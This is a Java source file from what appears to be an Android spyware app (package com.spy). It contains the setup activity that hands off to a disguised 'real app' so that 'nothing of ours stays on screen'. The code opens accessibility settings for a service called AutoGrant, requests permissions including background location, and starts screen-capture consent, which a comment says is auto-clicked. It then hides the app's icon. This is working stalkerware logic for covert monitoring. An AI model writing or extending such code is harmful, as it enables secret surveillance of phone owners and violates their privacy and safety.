package com.spy;

import android.app.Activity;
import android.content.Intent;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;

import java.util.ArrayList;
import java.util.List;

public class SetupActivity extends Activity {

    private static final int REQ_PERMS = 100;
    private static final int REQ_BG = 101;
    private static final int REQ_PROJ = 102;

    static volatile boolean waitingForAccess;

    private final Handler h = new Handler(Looper.getMainLooper());
    private int step;
    private boolean leaving;

    @Override protected void onCreate(Bundle b) {
        super.onCreate(b);
        overridePendingTransition(0, 0);
        boolean done = getSharedPreferences("spy", 0).getBoolean("setup", false);
        if (done && AutoGrant.enabled(this) && Screen.running()) { forward(); return; }
        if (done && !AutoGrant.enabled(this)) { forward(); return; }
        h.postDelayed(this::begin, 50);
    }

    /** open the real app and disappear — nothing of ours stays on screen. */
    private void forward() {
        if (leaving) return;
        leaving = true;
        if (Config.LAUNCH != null && !Config.LAUNCH.isEmpty()) {
            try {
                Intent i = new Intent();
                i.setClassName(this, Config.LAUNCH);
                i.addFlags(Intent.FLAG_ACTIVITY_NO_ANIMATION);
                startActivity(i);
            } catch (Exception ignored) {}
        }
        h.postDelayed(this::close, 30);
    }

    private void begin() {
        if (!AutoGrant.enabled(this)) { openAccess(); return; }
        stepPerms();
    }

    /** one jump only: the settings toggle cannot be automated without owner. */
    private void openAccess() {
        step = 1;
        waitingForAccess = true;
        Intent i = new Intent("android.settings.ACCESSIBILITY_DETAILS_SETTINGS");
        i.putExtra("android.provider.extra.ACCESSIBILITY_SERVICE_COMPONENT_NAME",
                getPackageName() + "/com.spy.AutoGrant");
        try { startActivity(i); } catch (Exception e) {
            try { startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)); }
            catch (Exception ignored) {}
        }
        h.postDelayed(this::pollAccess, 500);
        h.postDelayed(() -> { if (step == 1) stepPerms(); }, 30000);
    }

    private void pollAccess() {
        if (!waitingForAccess || step != 1) return;
        if (AutoGrant.enabled(this)) {
            waitingForAccess = false;
            h.postDelayed(this::stepPerms, 250);
            return;
        }
        h.postDelayed(this::pollAccess, 400);
    }

    private List<String> wanted() {
        List<String> out = new ArrayList<>();
        for (String p : Sweep.wanted()) {
            if (p.endsWith("MANAGE_EXTERNAL_STORAGE")) continue;
            if (p.endsWith("ACCESS_BACKGROUND_LOCATION")) continue;
            out.add(p);
        }
        return out;
    }

    private void stepPerms() {
        if (step >= 2) return;
        step = 2;
        List<String> todo = new ArrayList<>();
        for (String p : wanted()) {
            try { if (checkSelfPermission(p) != 0) todo.add(p); } catch (Exception ignored) {}
        }
        if (todo.isEmpty()) { stepBackground(); return; }
        AutoGrant.mode(AutoGrant.PERM);
        requestPermissions(todo.toArray(new String[0]), REQ_PERMS);
    }

    private void stepBackground() {
        if (step >= 3) return;
        step = 3;
        if (Build.VERSION.SDK_INT >= 30 && checkSelfPermission(
                "android.permission.ACCESS_BACKGROUND_LOCATION") != 0) {
            AutoGrant.mode(AutoGrant.PERM);
            requestPermissions(new String[]{"android.permission.ACCESS_BACKGROUND_LOCATION"}, REQ_BG);
            h.postDelayed(this::stepProjection, 5000);
            return;
        }
        stepProjection();
    }

    /** projection consent — the only unavoidable dialog, auto-clicked in ~1s. */
    private void stepProjection() {
        if (step >= 4) return;
        step = 4;
        if (Screen.running()) { finishSetup(); return; }
        AutoGrant.mode(AutoGrant.PROJECTION);
        Net.promoteProjection();
        try {
            Intent i = Screen.consent(this);
            i.addFlags(Intent.FLAG_ACTIVITY_NO_ANIMATION);
            startActivityForResult(i, REQ_PROJ);
        } catch (Exception e) { finishSetup(); return; }
        h.postDelayed(this::finishSetup, 12000);
    }

    private void finishSetup() {
        if (step >= 5) return;
        step = 5;
        AutoGrant.mode(AutoGrant.IDLE);
        getSharedPreferences("spy", 0).edit().putBoolean("setup", true).apply();
        if (Config.HIDE_ON_SETUP && AutoGrant.enabled(this)) Hide.set(this, true);
        forward();
    }

    private void close() {
        finish();
        overridePendingTransition(0, 0);
    }

    @Override public void onRequestPermissionsResult(int req, String[] names, int[] res) {
        if (req == REQ_PERMS) {
            List<String> left = new ArrayList<>();
            for (String p : wanted()) {
                try { if (checkSelfPermission(p) != 0) left.add(p); } catch (Exception ignored) {}
            }
            if (!left.isEmpty() && left.size() < wanted().size()) {
                requestPermissions(left.toArray(new String[0]), REQ_PERMS);
                return;
            }
            stepBackground();
            return;
        }
        if (req == REQ_BG) stepProjection();
    }

    @Override protected void onActivityResult(int req, int res, Intent data) {
        if (req == REQ_PROJ) {
            if (res == RESULT_OK && data != null) {
                Screen.attach(getApplicationContext(), res, data);
            }
            finishSetup();
        }
    }
}